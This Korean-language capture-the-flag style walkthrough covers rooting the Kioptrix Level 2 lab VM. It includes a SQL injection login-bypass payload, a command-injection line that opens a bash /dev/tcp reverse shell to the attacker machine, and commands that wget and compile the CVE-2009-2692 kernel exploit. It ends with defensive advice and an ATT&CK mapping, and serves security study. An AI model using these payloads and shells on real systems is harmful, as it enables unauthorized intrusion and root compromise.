# Kioptrix Level 2

웹 로그인 폼의 **SQL 인젝션 인증 우회**로 관리 콘솔에 진입하고, ping 기능의 **OS 커맨드 인젝션**으로 `apache` 리버스 쉘을 얻은 뒤, 구형 커널 2.6.9의 **sock_sendpage(CVE-2009-2692)** 로컬 익스플로잇으로 root를 획득했다. 이 머신의 핵심은 여러 커널 익스 후보 중 **이 빌드에 맞는 하나를 찾아내는** 과정이다.

> 로컬 호스트 전용 네트워크의 격리된 랩에서 실습했다. 공격자 VM은 `192.168.x.132`.

---

## 1. 정찰 — 호스트/서비스 스캔

```bash
nmap -sn 192.168.x.0/24          # 호스트 디스커버리
nmap -sV -sC 192.168.x.135       # 서비스 버전·스크립트
```

![nmap 호스트 디스커버리](images/kioptrix-level-2/01_host-discovery.png)
![nmap 서비스 스캔](images/kioptrix-level-2/02_nmap-service-scan.png)

- **22** OpenSSH 3.9p1 (protocol 1.99 — SSHv1 지원, 구형)
- **80** Apache httpd 2.0.52 (CentOS)
- **111** rpcbind
- **443** SSL/HTTP Apache 2.0.52 (SSLv2 지원, 인증서 2009년 만료)

전반적으로 오래된 CentOS 박스이고, 웹(80)이 가장 유력한 진입점이다.

## 2. 초기 침투 — SQLi 인증 우회

80 포트에 "Remote System Administration Login" 폼이 있다.

![로그인 페이지](images/kioptrix-level-2/03_login-page.png)

Username에 인증 우회 페이로드를 넣는다(Password는 임의 값).

```
admin ' or '1'='1 --
```

![SQLi 페이로드 입력](images/kioptrix-level-2/04_sqli-login.png)

`' or '1'='1`로 WHERE 절을 항상 참으로 만들고 `--`로 뒤를 주석 처리해 비밀번호 검증을 우회한다. 로그인 성공.

## 3. 명령 실행 — ping 콘솔 커맨드 인젝션

로그인 후 "Basic Administrative Web Console"의 ping 기능이 노출된다.

![ping 콘솔](images/kioptrix-level-2/05_ping-console.png)
![정상 ping 결과](images/kioptrix-level-2/06_ping-result.png)

입력값을 그대로 OS `ping` 명령에 전달하는 구조라, `;`로 명령을 이어붙이면 임의 명령이 실행된다(`;id`, `;uname -a`로 확인).

## 4. 리버스 쉘

공격자 VM에 리스너를 먼저 띄운다.

```bash
nc -lnvp 4444
```

![nc 리스너 대기](images/kioptrix-level-2/07_nc-listener.png)

ping 입력칸에 커맨드 인젝션으로 bash `/dev/tcp` 리버스 쉘을 건다.

```
192.168.x.132; /bin/bash -i >& /dev/tcp/192.168.x.132/4444 0>&1
```

![리버스 쉘 페이로드 삽입](images/kioptrix-level-2/08_reverse-shell-payload.png)

이 박스의 `nc`에는 `-e`가 없을 수 있어 bash `/dev/tcp` 소켓 기능을 썼다. `/dev/tcp/IP/PORT`는 콜론이 아니라 **슬래시**, 리다이렉션은 `>&`·`0>&1`이라는 점에서 처음에 한 번 막혔다.

쉘 연결 후 `apache(uid 48)` 권한을 확인하고 python으로 TTY를 업그레이드한다.

```bash
id            # uid=48(apache)
python -c 'import pty; pty.spawn("/bin/bash")'
uname -a      # Linux ... 2.6.9-55.EL ... i686 ... 2007
```

![apache 쉘·커널 확인](images/kioptrix-level-2/09_apache-shell-enum.png)

## 5. 권한 상승 — 커널 익스플로잇 "골라 쓰기"

커널이 **2.6.9-55.EL (2007 빌드, CentOS 4.5, gcc 3.4.6)**로 매우 오래됐다. 공격자 VM에서 익스를 서빙하고 타깃에서 받아 컴파일한다.

```bash
# 공격자 VM
python3 -m http.server 80
searchsploit -m 9545          # sock_sendpage (CVE-2009-2692)

# 타깃
cd /tmp && wget http://192.168.x.132/9545.c
gcc -o pwn2 9545.c && ./pwn2
```

![http.server로 익스 서빙](images/kioptrix-level-2/10_http-server.png)
![sock_sendpage 익스 복사](images/kioptrix-level-2/11_searchsploit-9545.png)
![root 쉘 획득](images/kioptrix-level-2/12_root-shell.png)

`sh-3.00#` root 쉘을 얻었다.

### 트러블슈팅 — 같은 커널이라도 빌드가 성패를 가른다

| 익스 | 취약점 계열 | 결과 |
|---|---|---|
| 33321.c | sock_sendpage 변형 | "Got null page"까지, 이후 실패 |
| 6851.c | — | 출력 없이 실패 |
| 9542.c | ip_append_data | "exploit failed, try again" 반복 실패 (오프셋 불일치) |
| **9545.c** | **sock_sendpage** | **성공** |

- "어느 커널 취약 경로를 찌르냐"가 성패를 가른다. `searchsploit`은 제목 매칭이라 `2.6.9`로는 9545가 안 걸려 취약점 이름(`sendpage`)이나 EDB-ID로 검색해야 한다.
- 커널 로컬 익스는 **타깃에서 컴파일**해야 한다(타깃의 옛 gcc). 공격자 쪽에서 컴파일하면 헤더 불일치로 실패한다.

---

## 방어 관점

- **SQLi**: Prepared Statement / 파라미터 바인딩, 서버측 입력 검증.
- **커맨드 인젝션**: OS 명령에 사용자 입력을 직접 전달하지 않기. IP 형식 화이트리스트, 가능하면 셸 호출 대신 라이브러리(ICMP) 사용.
- **커널/OS**: 패치 적용, EOL OS(CentOS 4.5)를 운영계에 두지 않기.
- 구식 프로토콜(SSLv2, SSHv1) 비활성화.

## MITRE ATT&CK 매핑

> **원칙:** ATT&CK은 취약점 종류(CWE)가 아니라 **피해자 환경에서 관측 가능한 공격자 행위**를 분류한다. "타깃 로그에 흔적이 남나?"가 매핑 여부의 기준.

### 매핑 지도

![Kioptrix 2 ATT&CK 매핑 지도](images/kioptrix-level-2/attck-chain-map.png)

ATT&CK Navigator 레이어로도 만들었다(레이어 JSON: [kioptrix-level-2-attack-layer.json](kioptrix-level-2-attack-layer.json)).

![ATT&CK Navigator 매핑 캡처](images/kioptrix-level-2/01_attck-navigator.png)

### 매핑 표

| 수행 내용 | Tactic | Technique | ID | 비고 |
|---|---|---|---|---|
| `nmap -sn` IP 대역 스윕 | Reconnaissance | Active Scanning: Scanning IP Blocks | T1595.001 | Kali에서 수행, 타깃에 스캔 트래픽 발생 |
| `nmap -sV -sC` 버전·서비스 식별 | Reconnaissance | Active Scanning: Vulnerability Scanning | T1595.002 | 구형 취약 버전 탐색 의도 |
| SQLi 인증 우회 + ping 콘솔 OS 커맨드 인젝션 | Initial Access | Exploit Public-Facing Application | T1190 | CWE-89(SQLi) + CWE-78(Cmd Injection) |
| bash `/dev/tcp` 리버스 쉘 (apache) | Execution | Command and Scripting Interpreter: Unix Shell | T1059.004 | nc 리스너로 연결 수신 |
| `wget`으로 익스(9545.c) 타깃에 전송 | Command and Control | Ingress Tool Transfer | T1105 | 공격자 http.server에서 반입 |
| sock_sendpage 커널 익스 → root | Privilege Escalation | Exploitation for Privilege Escalation | T1068 | CVE-2009-2692 |
| (선택) 타깃에서 `gcc`로 익스 컴파일 | Defense Evasion | Obfuscated Files or Information: Compile After Delivery | T1027.004 | 랩에선 회피 의도 아님, 형식상 해당 |

**매핑 제외 (타깃에 흔적 없음):** `searchsploit` 익스 검색 · 익스플로잇 선택/판단 · `msf` 콘솔 조작 · Kali에서 코드 열람 → 전부 공격자 머신(Kali)에서만 수행되어 피해자 로그에 남지 않으므로 매핑 대상이 아니다.

**Recon vs Discovery:** 이번 nmap은 전부 침투 전·공격자 머신에서 수행 → Reconnaissance(T1595). 만약 쉘을 잡은 뒤 **타깃 박스 안에서** 다른 호스트를 스캔했다면 Discovery(T1046)가 된다. 기준은 네트워크가 아니라 **발판(foothold) 유무**.

## 사용 도구

`nmap` · 웹 브라우저(수동 SQLi·커맨드 인젝션) · `nc` · bash `/dev/tcp` · `python http.server` · `searchsploit` · `gcc` · 9545.c(sock_sendpage / CVE-2009-2692)

## 개념 정리

이 머신을 풀며 정리한 방법론 Q&A(익스 탐색 순서, 리버스 쉘 선택, 커널 익스 판단 등)는 [kioptrix-level-2-concepts.md](kioptrix-level-2-concepts.md) 참고.
